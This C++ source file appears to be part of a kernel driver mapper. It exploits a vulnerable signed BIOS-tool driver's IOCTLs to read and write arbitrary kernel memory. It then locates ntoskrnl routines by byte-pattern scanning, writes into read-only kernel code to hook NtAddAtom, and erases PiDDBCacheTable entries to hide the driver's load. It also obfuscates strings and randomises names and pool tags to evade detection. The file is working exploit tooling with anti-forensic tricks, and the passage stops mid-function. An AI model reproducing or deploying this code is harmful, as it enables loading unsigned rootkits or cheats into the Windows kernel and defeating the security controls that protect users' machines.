#include <impl/include.hxx>

// Session 3f: _open_osfhandle/_fdopen to wrap a FILE_FLAG_WRITE_THROUGH handle in ofstream.
#include <io.h>
#include <fcntl.h>

namespace intel_driver
{
	HANDLE h_device = NULL;
	ULONG64 ntoskrnl_address = 0;
	std::string cached_driver_name = "";
	static uint64_t cached_driver_section_kva_for_mm = 0;
	// Set when the driver was already resident (for example after an earlier run that could not
	// unload it). Such an instance cannot be stopped, so unload only releases our handle.
	static bool resident_driver_reused = false;

	std::wstring get_driver_name_w( )
	{
		if ( cached_driver_name.empty( ) )
		{
			char buffer[ 100 ]{};
			static const char alphanum[] =
				"abcdefghijklmnopqrstuvwxyz"
				"ABCDEFGHIJKLMNOPQRSTUVWXYZ";
			int len = rand( ) % 20 + 10;
			for ( int i = 0; i < len; ++i )
				buffer[ i ] = alphanum[ rand( ) % ( sizeof ( alphanum ) - 1 ) ];
			cached_driver_name = buffer;
		};

		std::wstring name( cached_driver_name.begin( ), cached_driver_name.end( ) );
		return name;
	};

	std::wstring get_temp_path( )
	{
		wchar_t temp_directory[ MAX_PATH + 1 ] = { 0 };
		const DWORD get_temp_path_ret = GetTempPathW( MAX_PATH + 1, temp_directory );

		if ( !get_temp_path_ret || get_temp_path_ret > MAX_PATH + 1 )
		{
			return {};
		};

		if ( temp_directory[ wcslen( temp_directory ) - 1 ] == L'\\' )
			temp_directory[ wcslen( temp_directory ) - 1 ] = 0x0;

		return std::wstring( temp_directory );
	};

	std::wstring get_driver_path( )
	{
		std::wstring temp = get_temp_path( );
		if ( temp.empty( ) ) 
		{
			return {};
		};
		return temp + std::wstring( skCrypt( L"\\" ) ) + get_driver_name_w( );
	};

	bool is_running( )
	{
		const HANDLE file_handle = CreateFileW( skCrypt( L"\\\\.\\BiosToolCommonDriver" ), GENERIC_READ | GENERIC_WRITE, 0, nullptr, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, nullptr );
		if ( file_handle != nullptr && file_handle != INVALID_HANDLE_VALUE )
		{
			CloseHandle( file_handle );
			return true;
		};

		// A resident driver keeps its device object even after its DOS link was removed, which is
		// what happens when an earlier run removed the service but could not unload the driver.
		const HANDLE global_handle = CreateFileW( skCrypt( L"\\\\.\\GLOBALROOT\\Device\\BiosToolCommonDriver" ), GENERIC_READ | GENERIC_WRITE, 0, nullptr, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, nullptr );
		if ( global_handle != nullptr && global_handle != INVALID_HANDLE_VALUE )
		{
			CloseHandle( global_handle );
			return true;
		};

		return false;
	};

	static bool open_device_handle( )
	{
		if ( h_device && h_device != INVALID_HANDLE_VALUE )
		{
			CloseHandle( h_device );
			h_device = INVALID_HANDLE_VALUE;
		};

		h_device = CreateFileW( skCrypt( L"\\\\.\\BiosToolCommonDriver" ), GENERIC_READ | GENERIC_WRITE, 0, nullptr, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, nullptr );
		if ( h_device && h_device != INVALID_HANDLE_VALUE )
			return true;

		// Fall back to the device object when the DOS link is missing.
		h_device = CreateFileW( skCrypt( L"\\\\.\\GLOBALROOT\\Device\\BiosToolCommonDriver" ), GENERIC_READ | GENERIC_WRITE, 0, nullptr, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, nullptr );
		return h_device && h_device != INVALID_HANDLE_VALUE;
	};

	uint64_t get_kernel_module_address( const std::string& module_name )
	{
		void* buffer = nullptr;
		DWORD buffer_size = 0;

		NTSTATUS status = NtQuerySystemInformation( static_cast< SYSTEM_INFORMATION_CLASS > ( nt::SystemModuleInformation ), buffer, buffer_size, &buffer_size );

		while ( status == STATUS_INFO_LENGTH_MISMATCH )
		{
			if ( buffer != nullptr )
				VirtualFree( buffer, 0, MEM_RELEASE );

			buffer = VirtualAlloc( nullptr, buffer_size, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE );
			status = NtQuerySystemInformation( static_cast< SYSTEM_INFORMATION_CLASS > ( nt::SystemModuleInformation ), buffer, buffer_size, &buffer_size );
		};

		if ( !NT_SUCCESS( status ) )
		{
			if ( buffer != nullptr )
				VirtualFree( buffer, 0, MEM_RELEASE );

			return 0;
		};

		const auto modules = static_cast< nt::PRTL_PROCESS_MODULES > ( buffer );
		if ( !modules )
			return 0;

		for ( auto i = 0u; i < modules->NumberOfModules; ++i ) 
		{
			const std::string current_module_name = std::string( reinterpret_cast< char* > ( modules->Modules[ i ].FullPathName ) + modules->Modules[ i ].OffsetToFileName );

			if ( !_stricmp( current_module_name.c_str( ), module_name.c_str( ) ) )
			{
				const uint64_t result = reinterpret_cast< uint64_t > ( modules->Modules[ i ].ImageBase );
				VirtualFree( buffer, 0, MEM_RELEASE );
				return result;
			};
		};

		VirtualFree( buffer, 0, MEM_RELEASE );
		return 0;
	};

	static bool physical_address_is_usable( uint64_t physical_address )
	{
		// Session-3b probe (23.12.2026 19:40): ioctl_physical_read returned a valid MZ header at
		// the FULL 64-bit physical address 0x123c00000, so the physical read/write handlers DO
		// consume the complete address, not just the low 32 bits (that was never verified against
		// the closed-source driver). Any non-zero PA is addressable.
		return physical_address != 0;
	};

	bool set_memory( uint64_t address, uint32_t value, uint64_t size )
	{
		if ( !address || !size )
			return false;

		std::vector< uint8_t > pattern( static_cast< size_t >( size ) );
		const uint8_t* value_bytes = reinterpret_cast< const uint8_t* >( &value );
		for ( size_t i = 0; i < pattern.size( ); ++i )
			pattern[ i ] = value_bytes[ i & 3 ];

		return write_memory( address, pattern.data( ), size );
	};

	bool get_physical_address( uint64_t address, uint64_t* out_physical_address )
	{
		if ( !h_device || h_device == INVALID_HANDLE_VALUE || !address || !out_physical_address )
			return false;

		uint64_t virtual_address = address;
		BIOS_DRIVER_STATUS_VALUE response = {0};
		DWORD bytes_returned = 0;

		if ( !DeviceIoControl( h_device, ioctl_translate_va, &virtual_address, sizeof ( virtual_address ),
			&response, sizeof ( response ), &bytes_returned, nullptr ) )
			return false;

		if ( response.status != 0 || !response.value )
			return false;

		*out_physical_address = response.value;
		return true;
	};

	bool read_memory_physical( uint64_t address, void* buffer, uint64_t size )
	{
		if ( !h_device || h_device == INVALID_HANDLE_VALUE || !address || !buffer || !size )
			return false;

		uint8_t* output = static_cast< uint8_t* >( buffer );
		uint64_t current = address;
		uint64_t remaining = size;

		// The driver expects a 0x10 byte input ({ physical address, size }) and a 0x1008 byte output
		// buffer, with the copied bytes placed at offset 8. METHOD_BUFFERED lets us share the buffer.
		alignas( 16 ) uint8_t io[ sizeof( BIOS_PHYSICAL_READ_OUTPUT ) ] = {0};

		while ( remaining )
		{
			const uint32_t page_offset = static_cast< uint32_t >( current & 0xFFF );
			const uint32_t chunk = static_cast< uint32_t >(
				std::min< uint64_t >( remaining, 0x1000 - page_offset ) );

			uint64_t physical_address = 0;
			if ( !get_physical_address( current, &physical_address ) ||
				!physical_address_is_usable( physical_address ) )
				return false;

			*reinterpret_cast< uint64_t* >( io ) = physical_address;
			*reinterpret_cast< uint32_t* >( io + 8 ) = chunk;
			*reinterpret_cast< uint32_t* >( io + 12 ) = 0;

			DWORD bytes_returned = 0;
			if ( !DeviceIoControl( h_device, ioctl_physical_read, io, 0x10, io, sizeof ( io ), &bytes_returned, nullptr ) )
				return false;

			if ( *reinterpret_cast< uint32_t* >( io ) != 0 )
				return false;

			std::memcpy( output, io + 8, chunk );

			output += chunk;
			current += chunk;
			remaining -= chunk;
		}

		return true;
	};

	bool write_memory_physical( uint64_t address, void* buffer, uint64_t size )
	{
		if ( !h_device || h_device == INVALID_HANDLE_VALUE || !address || !buffer || !size )
			return false;

		const uint8_t* input = static_cast< const uint8_t* >( buffer );
		uint64_t current = address;
		uint64_t remaining = size;
		BIOS_DRIVER_STATUS_VALUE response = {0};

		while ( remaining )
		{
			const uint32_t page_offset = static_cast< uint32_t >( current & 0xFFF );
			const uint32_t chunk = static_cast< uint32_t >(
				std::min< uint64_t >( remaining, 0x1000 - page_offset ) );

			uint64_t physical_address = 0;
			if ( !get_physical_address( current, &physical_address ) ||
				!physical_address_is_usable( physical_address ) )
				return false;

			BIOS_PHYSICAL_WRITE_INPUT request = {0};
			request.size = chunk;
			request.source = reinterpret_cast< uint64_t >( input );
			request.physical_address = physical_address;

			DWORD bytes_returned = 0;
			if ( !DeviceIoControl( h_device, ioctl_physical_write, &request, sizeof ( request ),
				&response, sizeof ( response ), &bytes_returned, nullptr ) )
				return false;

			if ( response.status != 0 )
				return false;

			input += chunk;
			current += chunk;
			remaining -= chunk;
		}

		return true;
	};

	bool read_memory( uint64_t address, void* buffer, uint64_t size )
	{
		if ( !address || !buffer || !size )
			return false;

		if ( read_memory_physical( address, buffer, size ) )
			return true;

		// Some pages live above 4 GB, which the driver's physical handlers cannot address. Copy
		// through a kernel memcpy call instead; that works for any virtual address.
		return kernel_copy_memory( reinterpret_cast< uint64_t >( buffer ), address, size );
	};

	bool write_memory( uint64_t address, void* buffer, uint64_t size )
	{
		if ( !address || !buffer || !size )
			return false;

		if ( write_memory_physical( address, buffer, size ) )
			return true;

		return kernel_copy_memory( address, reinterpret_cast< uint64_t >( buffer ), size );
	};

	bool write_to_readonly_memory( uint64_t address, void* buffer, uint32_t size )
	{
		// This path installs the NtAddAtom hook, so it must never use the kernel memcpy fallback
		// (that would need the hook it is about to write). The physical write handler maps the page
		// writable, so the target read-only PTE bit is irrelevant.
		return write_memory_physical( address, buffer, size );
	};

	PVOID resolve_relative_address(_In_ PVOID instruction_pointer, _In_ ULONG offset, _In_ ULONG instruction_size )
	{
		ULONG_PTR instruction = ( ULONG_PTR )instruction_pointer;
		LONG rip_offset = 0;
		if ( !read_memory( instruction + offset, &rip_offset, sizeof ( LONG )) )
		{
			return nullptr;
		};

		PVOID resolved_address = ( PVOID )( instruction + instruction_size + rip_offset );
		return resolved_address;
	};

	static PVOID resolve_relative_address_uintptr_t( uintptr_t instruction_pointer, ULONG offset, ULONG instruction_size )
	{
		return resolve_relative_address( reinterpret_cast< PVOID > ( instruction_pointer ), offset, instruction_size );
	};

	uint64_t get_kernel_module_export( uint64_t kernel_module_base, const std::string& function_name )
	{
		if ( !kernel_module_base )
			return 0;

		IMAGE_DOS_HEADER dos_header = {0};
		IMAGE_NT_HEADERS64 nt_headers = {0};

		if ( !read_memory( kernel_module_base, &dos_header, sizeof ( dos_header )) || dos_header.e_magic != IMAGE_DOS_SIGNATURE ||
			!read_memory( kernel_module_base + dos_header.e_lfanew, &nt_headers, sizeof ( nt_headers )) || nt_headers.Signature != IMAGE_NT_SIGNATURE )
			return 0;

		const auto export_base = nt_headers.OptionalHeader.DataDirectory[ IMAGE_DIRECTORY_ENTRY_EXPORT ].VirtualAddress;
		const auto export_base_size = nt_headers.OptionalHeader.DataDirectory[ IMAGE_DIRECTORY_ENTRY_EXPORT ].Size;
		if ( !export_base || !export_base_size )
			return 0;

		const auto export_data = reinterpret_cast< PIMAGE_EXPORT_DIRECTORY > ( VirtualAlloc( nullptr, export_base_size, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE ) );

		if ( !read_memory( kernel_module_base + export_base, export_data, export_base_size ) )
		{
			VirtualFree( export_data, 0, MEM_RELEASE );
			return 0;
		};

		const auto delta = reinterpret_cast< uint64_t > ( export_data) - export_base;
		const auto name_table = reinterpret_cast< uint32_t* > ( export_data->AddressOfNames + delta );
		const auto ordinal_table = reinterpret_cast< uint16_t* > ( export_data->AddressOfNameOrdinals + delta );
		const auto function_table = reinterpret_cast< uint32_t* > ( export_data->AddressOfFunctions + delta );

		for ( auto i = 0u; i < export_data->NumberOfNames; ++i )
		{
			const std::string current_function_name = std::string( reinterpret_cast< char* > ( name_table[ i ] + delta ) );
			if ( !_stricmp( current_function_name.c_str( ), function_name.c_str( ) ))
			{
				const auto function_ordinal = ordinal_table[ i ];
				if ( function_table[ function_ordinal ] <= 0x1000 )
				{
					return 0;
				};

				const auto function_address = kernel_module_base + function_table[ function_ordinal ];
				if ( function_address >= kernel_module_base + export_base && function_address <= kernel_module_base + export_base + export_base_size )
				{
					VirtualFree( export_data, 0, MEM_RELEASE );
					return 0;
				};

				VirtualFree( export_data, 0, MEM_RELEASE );
				return function_address;
			};
		};

		VirtualFree( export_data, 0, MEM_RELEASE );
		return 0;
	};

	bool ex_release_resource_lite( PVOID resource ) 
	{
		if ( !resource )
			return false;
		static uint64_t kernel_ex_release_resource_lite = get_kernel_module_export( ntoskrnl_address, std::string( skCrypt( "ExReleaseResourceLite" ) ) );
		if ( !kernel_ex_release_resource_lite )
		{
			return false;
		};
		return call_kfc< void > ( nullptr, kernel_ex_release_resource_lite, resource );
	};

	bool ex_acquire_resource_exclusive_lite( PVOID resource, BOOLEAN wait )
	{
		if ( !resource )
			return 0;
		static uint64_t kfc = get_kernel_module_export( ntoskrnl_address, std::string( skCrypt( "ExAcquireResourceExclusiveLite" ) ) );
		if ( !kfc )
		{
			return 0;
		};
		BOOLEAN out;
		return (call_kfc(&out, kfc, resource, wait) && out );
	};

	BOOLEAN rtl_delete_element_generic_table_avl( PVOID table, PVOID buffer )
	{
		if ( !table )
			return false;
		static uint64_t kernel_rtl_delete_element_generic_table_avl = get_kernel_module_export( ntoskrnl_address, std::string( skCrypt( "RtlDeleteElementGenericTableAvl" ) ) );
		if ( !kernel_rtl_delete_element_generic_table_avl )
		{
			return false;
		};
		bool out;
		return (call_kfc(&out, kernel_rtl_delete_element_generic_table_avl, table, buffer) && out );
	};


	PVOID rtl_lookup_element_generic_table_avl( nt::PRTL_AVL_TABLE table, PVOID buffer )
	{
		if ( !table )
			return nullptr;
		static uint64_t kernel_rtl_lookup_element_generic_table_avl = get_kernel_module_export( ntoskrnl_address, std::string( skCrypt( "RtlLookupElementGenericTableAvl" ) ) );
		if ( !kernel_rtl_lookup_element_generic_table_avl )
		{
			return nullptr;
		};
		PVOID out;
		if ( !call_kfc(&out, kernel_rtl_lookup_element_generic_table_avl, table, buffer ) )
			return 0;
		return out;
	};

	PVOID rtl_enumerate_generic_table_without_splaying_avl( nt::PRTL_AVL_TABLE table, PVOID* restart_key )
	{
		if ( !table || !restart_key )
			return nullptr;
		static uint64_t kernel_rtl_enumerate_generic_table_without_splaying_avl =
			get_kernel_module_export( ntoskrnl_address, std::string( skCrypt( "RtlEnumerateGenericTableWithoutSplayingAvl" ) ) );
		if ( !kernel_rtl_enumerate_generic_table_without_splaying_avl )
			return nullptr;
		PVOID out{};
		if ( !call_kfc(&out, kernel_rtl_enumerate_generic_table_without_splaying_avl, table, restart_key ) )
			return nullptr;
		return out;
	};

	BOOLEAN data_compare( const BYTE* data, const BYTE* mask, const char* mask_size )
	{
		for ( ; *mask_size; ++mask_size, ++data, ++mask )
			if ( *mask_size == 'x' && *data != *mask )
				return 0;

		return (*mask_size) == 0;
	};

	uintptr_t find_pattern( uintptr_t address, uintptr_t length, BYTE* mask, const char* mask_size )
	{
		size_t max_len = length - strlen( mask_size );

		for ( uintptr_t i = 0; i < max_len; i++ )
			if ( data_compare( ( BYTE* )( address + i ), mask, mask_size ) )
				return ( uintptr_t )( address + i );

		return 0;
	};

	PVOID find_section( const char* section_name, uintptr_t module_pointer, PULONG size )
	{
		size_t name_length = strlen( section_name );
		PIMAGE_NT_HEADERS headers = ( PIMAGE_NT_HEADERS )( module_pointer + ( ( PIMAGE_DOS_HEADER ) module_pointer )->e_lfanew );
		PIMAGE_SECTION_HEADER sections = IMAGE_FIRST_SECTION( headers );

		for ( DWORD i = 0; i < headers->FileHeader.NumberOfSections; ++i )
		{
			PIMAGE_SECTION_HEADER section = &sections[ i ];
			if ( memcmp( section->Name, section_name, name_length ) == 0 &&
				name_length == strlen( ( char* ) section->Name ) )
			{
				if ( !section->VirtualAddress )
				{
					return 0;
				};

				if ( size )
				{
					*size = section->Misc.VirtualSize;
				};

				return ( PVOID )( module_pointer + section->VirtualAddress );
			};
		};

		return 0;
	};

	uintptr_t find_pattern_kernel( uintptr_t address, uintptr_t length, BYTE* mask, const char* mask_size )
	{
		if ( !address )
		{
			return 0;
		};

		if ( length > 1024 * 1024 * 1024 )
		{
			return 0;
		};

		auto section_data = std::make_unique< BYTE[] >(length );
		if ( !read_memory( address, section_data.get( ), length ) )
		{
			return 0;
		};

		auto result = find_pattern((uintptr_t)section_data.get( ), length, mask, mask_size );
		if ( result <= 0 )
		{
			return 0;
		};

		result = address - (uintptr_t)section_data.get( ) + result;
		return result;
	};

	uintptr_t find_section_kernel( const char* section_name, uintptr_t module_pointer, PULONG size )
	{
		if ( !module_pointer )
			return 0;

		BYTE headers[0x1000];
		if ( !read_memory( module_pointer, headers, 0x1000 ) )
		{
			return 0;
		};

		ULONG section_size = 0;
		uintptr_t section = (uintptr_t)find_section( section_name, (uintptr_t)headers, &section_size );
		if ( !section || !section_size )
		{
			return 0;
		};

		if ( size )
			*size = section_size;
		return section - (uintptr_t)headers + module_pointer;
	};

	uintptr_t find_pattern_in_section_kernel( const char* section_name, uintptr_t module_pointer, BYTE* mask, const char* mask_size )
	{
		ULONG section_size = 0;
		uintptr_t section = find_section_kernel( section_name, module_pointer, &section_size );
		return find_pattern_kernel( section, section_size, mask, mask_size );
	};

	uint64_t mm_allocate_independent_pages_ex( uint32_t size )
	{
		uint64_t allocated_pages{};

		static uint64_t kernel_mm_allocate_independent_pages_ex = 0;
		if ( !kernel_mm_allocate_independent_pages_ex )
		{
			kernel_mm_allocate_independent_pages_ex = find_pattern_in_section_kernel( skCrypt( ".text" ), ntoskrnl_address,
				(BYTE*)"\x41\x8B\xD6\xB9\x00\x10\x00\x00\xE8\x00\x00\x00\x00\x48\x8B\xD8",
				skCrypt( "xxxxxxxxx????xxx" ) );
			if ( !kernel_mm_allocate_independent_pages_ex )
			{
				return 0;
			};

			kernel_mm_allocate_independent_pages_ex += 8;

			kernel_mm_allocate_independent_pages_ex = (uint64_t)resolve_relative_address((PVOID)kernel_mm_allocate_independent_pages_ex, 1, 5 );
			if ( !kernel_mm_allocate_independent_pages_ex )
			{
				return 0;
			};
		};

		if ( !call_kfc(&allocated_pages, kernel_mm_allocate_independent_pages_ex, size, -1, 0, 0 ) )
			return 0;

		return allocated_pages;
	};

	bool mm_free_independent_pages( uint64_t address, uint32_t size )
	{
		static uint64_t kernel_mm_free_independent_pages = 0;

		if ( !kernel_mm_free_independent_pages )
		{
			kernel_mm_free_independent_pages = find_pattern_in_section_kernel( skCrypt( "PAGE" ), ntoskrnl_address,
				(BYTE*)"\xBA\x00\x60\x00\x00\x48\x8B\xCB\xE8\x00\x00\x00\x00\x48\x8D\x8B\x00\xF0\xFF\xFF",
				skCrypt( "xxxxxxxxx????xxxxxxx" ) );
			if ( !kernel_mm_free_independent_pages )
			{
				kernel_mm_free_independent_pages = find_pattern_in_section_kernel( skCrypt( "PAGE" ), ntoskrnl_address,
					(BYTE*)"\x8B\x15\x00\x00\x00\x00\x48\x8B\xCB\xE8\x00\x00\x00\x00\x48\x8D\x8B",
					skCrypt( "xx????xxxx????xxx" ) );

				if ( !kernel_mm_free_independent_pages )
				{
					return false;
				};

				kernel_mm_free_independent_pages += 9;
			}
			else
			{
				kernel_mm_free_independent_pages += 8;
			};

			kernel_mm_free_independent_pages = (uint64_t)resolve_relative_address((PVOID)kernel_mm_free_independent_pages, 1, 5 );
			if ( !kernel_mm_free_independent_pages )
			{
				return false;
			};
		};

		uint64_t result{};
		return call_kfc(&result, kernel_mm_free_independent_pages, address, size );
	};

	BOOLEAN mm_set_page_protection( uint64_t address, uint32_t size, ULONG new_protect )
	{
		if ( !address )
		{
			return FALSE;
		};

		static uint64_t kernel_mm_set_page_protection = 0;

		if ( !kernel_mm_set_page_protection )
		{
			kernel_mm_set_page_protection = find_pattern_in_section_kernel( skCrypt( "PAGELK" ), ntoskrnl_address,
				(BYTE*)"\x0F\x45\x00\x00\x8D\x00\x00\x00\xFF\xFF\xE8",
				skCrypt( "xx??x???xxx" ) );
			if ( !kernel_mm_set_page_protection )
			{
				kernel_mm_set_page_protection = find_pattern_in_section_kernel( skCrypt( "PAGELK" ), ntoskrnl_address,
					(BYTE*)"\x0F\x45\x00\x00\x45\x8B\x00\x00\x00\x00\x8D\x00\x00\x00\x00\x00\x00\xFF\xFF\xE8",
					skCrypt( "xx??xx????x???xxx" ) );

				if ( !kernel_mm_set_page_protection )
				{
					return FALSE;
				};

				kernel_mm_set_page_protection += 13;
			}
			else
			{
				kernel_mm_set_page_protection += 10;
			};

			kernel_mm_set_page_protection = (uint64_t)resolve_relative_address((PVOID)kernel_mm_set_page_protection, 1, 5 );
			if ( !kernel_mm_set_page_protection )
			{
				return FALSE;
			};
	    };

		BOOLEAN set_prot_status{};
		if ( !call_kfc(&set_prot_status, kernel_mm_set_page_protection, address, size, new_protect ) )
			return FALSE;

		return set_prot_status;
	};

	inline ULONG mapper_pool_tag( )
	{
		static ULONG tag = 0;
		if ( tag != 0 )
			return tag;

		LARGE_INTEGER qpc{ };
		QueryPerformanceCounter( &qpc );
		const ULONG mix = static_cast< ULONG >(
			( static_cast< ULONG_PTR >( GetTickCount64( ) ) ^
				( static_cast< ULONG_PTR >( GetCurrentProcessId( ) ) << 13 ) ^
				( static_cast< ULONG_PTR >( GetCurrentThreadId( ) ) << 7 ) ^
				static_cast< ULONG_PTR >( qpc.QuadPart ) ) );

		tag = mix ? mix : 0x3F4D4D50u;
		return tag;
	};

	uint64_t allocate_pool( nt::POOL_TYPE pool_type, uint64_t size )
	{
		if ( !size )
			return 0;

		static uint64_t kernel_ex_allocate_pool_with_quota = get_kernel_module_export( ntoskrnl_address, std::string( skCrypt( "ExAllocatePoolWithQuotaTag" ) ) );
		static uint64_t kernel_ex_allocate_pool_priority = get_kernel_module_export( ntoskrnl_address, std::string( skCrypt( "ExAllocatePoolPriorityUninitialized" ) ) );
		static uint64_t kernel_ex_allocate_pool = get_kernel_module_export( ntoskrnl_address, std::string( skCrypt( "ExAllocatePoolWithTag" ) ) );

		uint64_t kernel_alloc_func = 0;
		if ( kernel_ex_allocate_pool_with_quota )
			kernel_alloc_func = kernel_ex_allocate_pool_with_quota;
		else if ( kernel_ex_allocate_pool_priority )
			kernel_alloc_func = kernel_ex_allocate_pool_priority;
		else if ( kernel_ex_allocate_pool )
			kernel_alloc_func = kernel_ex_allocate_pool;
		else
			return 0;

		uint64_t allocated_pool = 0;
		const ULONG tag = mapper_pool_tag( );

		// Pool blocks on this machine usually land above 4 GB, so callers must be able to write to
		// them through the kernel memcpy fallback in write_memory. Keep the allocation simple.
		if ( !call_kfc( &allocated_pool, kernel_alloc_func, pool_type, size, tag ) || !allocated_pool )
			return 0;

		return allocated_pool;
	};

	uint64_t allocate_pool_ex2( nt::POOL_TYPE pool_type, uint64_t size )
	{
		if ( !size )
			return 0;

		static uint64_t kernel_ex_allocate_pool2 = get_kernel_module_export( ntoskrnl_address, std::string( skCrypt( "ExAllocatePool2" ) ) );
		if ( !kernel_ex_allocate_pool2 )
			return allocate_pool( pool_type, size );

		uint64_t allocated_pool = 0;
		ULONG flags = 0x100;
		if ( pool_type == nt::POOL_TYPE::PagedPool )
			flags = 0x200;
		if ( !call_kfc( &allocated_pool, kernel_ex_allocate_pool2, flags, size, mapper_pool_tag( ) ) )
			return 0;

		return allocated_pool;
	};

	bool free_pool( uint64_t address )
	{
		if ( !address )
			return 0;

		static uint64_t kernel_ex_free_pool_with_tag = get_kernel_module_export( ntoskrnl_address, std::string( skCrypt( "ExFreePoolWithTag" ) ) );
		static uint64_t kernel_ex_free_pool = get_kernel_module_export( ntoskrnl_address, std::string( skCrypt( "ExFreePool" ) ) );

		if ( kernel_ex_free_pool_with_tag )
		{
			return call_kfc< void >( nullptr, kernel_ex_free_pool_with_tag, address, mapper_pool_tag( ) );
		};
		if ( kernel_ex_free_pool )
		{
			return call_kfc< void >( nullptr, kernel_ex_free_pool, address );
		};

		return 0;
	};

	static bool piddb_kernel_entry_name_matches_needle( uintptr_t entry_kern, const std::wstring& needle )
	{
		if ( !entry_kern || needle.empty( ) )
			return false;
		USHORT name_len = 0;
		if ( !read_memory( entry_kern + offsetof( nt::PiDDBCacheEntry, DriverName.Length ), &name_len, sizeof ( name_len ))
			|| !name_len || name_len > 32767 )
			return false;
		PWCH name_buf = nullptr;
		if ( !read_memory( entry_kern + offsetof( nt::PiDDBCacheEntry, DriverName.Buffer ), &name_buf, sizeof ( name_buf ))
			|| !name_buf )
			return false;
		std::vector<wchar_t> wide( static_cast< size_t > ( name_len) / sizeof ( wchar_t ) + 1u, 0 );
		if ( !read_memory( reinterpret_cast< uintptr_t > ( name_buf ), wide.data( ), name_len ) )
			return false;
		std::wstring haystack( wide.data( ) );
		std::wstring ndl = needle;
		for ( wchar_t& c : haystack )
			c = static_cast< wchar_t > ( std::towlower( static_cast< wint_t > ( static_cast< unsigned short > ( c ) )) );
		for ( wchar_t& c : ndl )
			c = static_cast< wchar_t > ( std::towlower( static_cast< wint_t > ( static_cast< unsigned short > ( c ) )) );
		return haystack.find( ndl) != std::wstring::npos;
	};

	static bool unlink_and_delete_piddb_entry( nt::PRTL_AVL_TABLE piddb_cache_table, nt::PiDDBCacheEntry* found_entry )
	{
		PLIST_ENTRY prev = nullptr;
		if ( !read_memory( reinterpret_cast< uintptr_t > ( found_entry) + offsetof( nt::PiDDBCacheEntry, List.Blink ), &prev, sizeof ( prev )) )
			return false;
		PLIST_ENTRY next = nullptr;
		if ( !read_memory( reinterpret_cast< uintptr_t > ( found_entry) + offsetof( nt::PiDDBCacheEntry, List.Flink ), &next, sizeof ( next )) )
			return false;
		if ( !write_memory( reinterpret_cast< uintptr_t > ( prev) + offsetof(_LIST_ENTRY, Flink ), &next, sizeof ( next )) )
			return false;
		if ( !write_memory( reinterpret_cast< uintptr_t > ( next) + offsetof(_LIST_ENTRY, Blink ), &prev, sizeof ( prev )) )
			return false;
		if ( !rtl_delete_element_generic_table_avl( piddb_cache_table, found_entry ) )
			return false;
		ULONG delete_count = 0;
		read_memory( reinterpret_cast< uintptr_t > ( piddb_cache_table) + offsetof( nt::RTL_AVL_TABLE, DeleteCount ),
			&delete_count, sizeof ( delete_count ));
		if ( delete_count > 0 )
		{
			delete_count--;
			write_memory( reinterpret_cast< uintptr_t > ( piddb_cache_table) + offsetof( nt::RTL_AVL_TABLE, DeleteCount ),
				&delete_count, sizeof ( delete_count ));
		};
		return true;
	};

	static bool remove_first_piddb_entry_matching_needle( nt::PRTL_AVL_TABLE piddb_cache_table, const std::wstring& needle )
	{
		PVOID restart_key = nullptr;
		for ( ;;)
		{
			PVOID element = rtl_enumerate_generic_table_without_splaying_avl( piddb_cache_table, &restart_key );
			if ( !element )
				return false;
			if ( piddb_kernel_entry_name_matches_needle( reinterpret_cast< uintptr_t > ( element ), needle ) )
				return unlink_and_delete_piddb_entry( piddb_cache_table, reinterpret_cast< nt::PiDDBCacheEntry* > ( element ) );
		};
	};

	static bool resolve_piddb_table( PVOID* piddb_lock_out, nt::PRTL_AVL_TABLE* piddb_cache_table_out )
	{
		if ( !piddb_lock_out || !piddb_cache_table_out )
			return false;

		auto piddb_lock_pointer = find_pattern_in_section_kernel( skCrypt( "PAGE" ), ntoskrnl_address,
			(PUCHAR)"\x8B\xD8\x85\xC0\x0F\x88\x00\x00\x00\x00\x65\x48\x8B\x04\x25\x00\x00\x00\x00\x66\xFF\x88\x00\x00\x00\x00\xB2\x01\x48\x8D\x0D\x00\x00\x00\x00\xE8\x00\x00\x00\x00\x4C\x8B\x00\x24",
			skCrypt( "xxxxxx????xxxxx????xxx????xxxxx????x????xx?x" ) );
		auto piddb_cache_table_pointer = find_pattern_in_section_kernel( skCrypt( "PAGE" ), ntoskrnl_address,
			(PUCHAR)"\x66\x03\xD2\x48\x8D\x0D", skCrypt( "xxxxxx" ) );

		if ( piddb_lock_pointer == NULL )
		{
			piddb_lock_pointer = find_pattern_in_section_kernel( skCrypt( "PAGE" ), ntoskrnl_address,
				(PUCHAR)"\x48\x8B\x0D\x00\x00\x00\x00\x48\x85\xC9\x0F\x85\x00\x00\x00\x00\x48\x8D\x0D\x00\x00\x00\x00\xE8\x00\x00\x00\x00\xE8", skCrypt( "xxx????xxxxx????xxx????x????x" ) );
			if ( piddb_lock_pointer == NULL )
			{
				piddb_lock_pointer = find_pattern_in_section_kernel( skCrypt( "PAGE" ), ntoskrnl_address,
					(PUCHAR)"\x8B\xD8\x85\xC0\x0F\x88\x00\x00\x00\x00\x65\x48\x8B\x04\x25\x00\x00\x00\x00\x48\x8D\x0D\x00\x00\x00\x00\xB2\x01\x66\xFF\x88\x00\x00\x00\x00\x90\xE8\x00\x00\x00\x00\x4C\x8B\x00\x24",
					skCrypt( "xxxxxx????xxxxx????xxx????xxxxx????xx????xx?x" ) );
				if ( piddb_lock_pointer == NULL )
					return false;
				piddb_lock_pointer += 19;
			}
			else
				piddb_lock_pointer += 16;
		}
		else
			piddb_lock_pointer += 28;

		if ( piddb_cache_table_pointer == NULL )
		{
			piddb_cache_table_pointer = find_pattern_in_section_kernel( skCrypt( "PAGE" ), ntoskrnl_address,
				(PUCHAR)"\x48\x8B\xF9\x33\xC0\x48\x8D\x0D", skCrypt( "xxxxxxxx" ) );
			if ( piddb_cache_table_pointer == NULL )
				return false;
			piddb_cache_table_pointer += 2;
		};

		*piddb_lock_out = resolve_relative_address( ( PVOID )piddb_lock_pointer, 3, 7 );
		*piddb_cache_table_out = ( nt::PRTL_AVL_TABLE )resolve_relative_address( ( PVOID )piddb_cache_table_pointer, 6, 10 );
		return *piddb_lock_out && *piddb_cache_table_out;
	};

	nt::PiDDBCacheEntry* piddb_lookup_entry( nt::PRTL_AVL_TABLE piddb_cache_table, ULONG timestamp, const wchar_t* name )
	{
		if ( !piddb_cache_table || !name )
			return nullptr;

		nt::PiDDBCacheEntry localentry{};
		localentry.TimeDateStamp = timestamp;
